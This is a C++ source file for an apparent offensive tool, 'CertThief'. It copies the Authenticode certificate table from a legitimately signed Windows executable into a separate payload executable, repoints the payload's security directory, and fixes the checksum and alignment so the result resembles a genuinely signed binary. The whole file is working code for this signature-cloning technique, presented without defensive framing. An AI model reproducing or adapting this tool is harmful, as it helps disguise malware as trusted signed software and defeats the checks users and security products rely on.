#include "CertThief.h"
#include <imagehlp.h>
#include <bcrypt.h>

#pragma comment(lib,"imagehlp.lib")
#pragma comment(lib,"bcrypt.lib")

bool CCertThief::Run(const char* pszSignedPath, const char* pszPayloadPath, const char* pszOutPath)
{
	bool status;

	status = m_SignedPe.Load(pszSignedPath);
	if (status)
	{
		status = m_PayloadPe.Load(pszPayloadPath);
		if (status)
		{
			status = ExtractCertificate();
			if (status)
			{
				status = MergeCertIntoPayload();
				if (status)
				{
					status = m_PayloadPe.Save(pszOutPath);
					if (status)
					{
						if (m_bFixChecksum)
						{
							status = RecalculateChecksum(pszOutPath);
						}

						if (status)
						{
							PrintImageHash();
							DBG_DEBUG("%s, wrote %s (%zu bytes total, cert starts at 0x%zx)",
								__FUNCTION__, pszOutPath, m_PayloadPe.Size(), m_cbCertOffset);
						}
					}
				}
			}
		}
	}

	return status;
}

bool CCertThief::ExtractCertificate()
{
	bool status = false;

	IMAGE_DATA_DIRECTORY DataDir = m_SignedPe.SecurityDir();
	if (DataDir.Size != 0)
	{
		if ((size_t)DataDir.VirtualAddress + DataDir.Size <= m_SignedPe.Size())
		{
			// note: for this one data directory, VirtualAddress is actually a raw file
			// offset, not an rva like every other entry. classic pe quirk.
			auto& SignedData = m_SignedPe.Bytes();
			m_CertBuffer.assign(SignedData.begin() + DataDir.VirtualAddress,
				SignedData.begin() + DataDir.VirtualAddress + DataDir.Size);

			DBG_DEBUG("%s, extracted cert table off=0x%x size=%u", __FUNCTION__, DataDir.VirtualAddress, DataDir.Size);
			PrintCertificateChain();

			if (m_bCorrupt && !m_CertBuffer.empty())
			{
				m_CertBuffer.back() ^= 0xff;
				DBG_DEBUG("%s, corrupted last byte of the cert blob on purpose", __FUNCTION__);
			}

			status = true;
		}
		else
		{
			DBG_ERROR("%s, cert table points past eof, source file is junk", __FUNCTION__);
		}
	}
	else
	{
		DBG_ERROR("%s, source has no cert table, pick an actually signed binary", __FUNCTION__);
	}

	return status;
}

void CCertThief::PrintCertificateChain()
{
	DWORD dwOffset = 0;
	int nIndex = 0;
	while (dwOffset + sizeof(WIN_CERTIFICATE) <= m_CertBuffer.size())
	{
		auto pCert = (WIN_CERTIFICATE*)(m_CertBuffer.data() + dwOffset);
		DBG_DEBUG("  cert %d: len=%u rev=%x type=%x", nIndex, pCert->dwLength, pCert->wRevision, pCert->wCertificateType);
		nIndex++;

		if (pCert->dwLength < sizeof(WIN_CERTIFICATE) || dwOffset + pCert->dwLength > m_CertBuffer.size())
		{
			DBG_ERROR("  cert %d: length looks wrong, bailing", nIndex - 1);
			break;
		}

		DWORD dwStep = (pCert->dwLength + 7) & ~7u; // entries are 8 byte aligned
		if (!dwStep)
			break;

		dwOffset += dwStep;
	}
}

bool CCertThief::MergeCertIntoPayload()
{
	DWORD dwNewOffset = (DWORD)m_PayloadPe.Size();
	if (m_bAlign)
		dwNewOffset = (dwNewOffset + 7) & ~7u; // real signed binaries keep this 8 byte aligned

	auto& PayloadData = m_PayloadPe.Bytes();
	PayloadData.resize(dwNewOffset, 0);
	m_cbCertOffset = PayloadData.size();
	PayloadData.insert(PayloadData.end(), m_CertBuffer.begin(), m_CertBuffer.end());

	bool status = m_PayloadPe.RefreshHeaders(); // buffer just got reallocated
	if (status)
	{
		m_PayloadPe.SetSecurityDir((DWORD)m_cbCertOffset, (DWORD)m_CertBuffer.size());
	}
	else
	{
		DBG_ERROR("%s, RefreshHeaders failed after splicing, payload is corrupt", __FUNCTION__);
	}

	return status;
}

bool CCertThief::RecalculateChecksum(const char* pszOutPath)
{
	bool status = false;

	DWORD dwHeaderSum = 0, dwChecksum = 0;
	if (MapFileAndCheckSumA(pszOutPath, &dwHeaderSum, &dwChecksum) == CHECKSUM_SUCCESS)
	{
		m_PayloadPe.SetChecksum(dwChecksum);
		status = m_PayloadPe.Save(pszOutPath);
		if (status)
		{
			DBG_DEBUG("%s, fixed up checksum: 0x%x", __FUNCTION__, dwChecksum);
		}
	}
	else
	{
		DBG_ERROR("%s, checksum calc failed, if this loads as a driver it'll probably get rejected there", __FUNCTION__);
	}

	return status;
}

void CCertThief::PrintImageHash()
{
	BYTE byDigest[32];
	BCRYPT_ALG_HANDLE hAlg = NULL;
	BCRYPT_HASH_HANDLE hHash = NULL;

	BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
	BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
	BCryptHashData(hHash, m_PayloadPe.Bytes().data(), (ULONG)m_cbCertOffset, 0);
	BCryptFinishHash(hHash, byDigest, 32, 0);
	BCryptDestroyHash(hHash);
	BCryptCloseAlgorithmProvider(hAlg, 0);

	char szHex[65];
	for (int i = 0; i < 32; i++)
	{
		sprintf_s(szHex + i * 2, 3, "%02x", byDigest[i]);
	}
	DBG_DEBUG("%s, sha256 of final image (not counting the cert bytes): %s", __FUNCTION__, szHex);
}
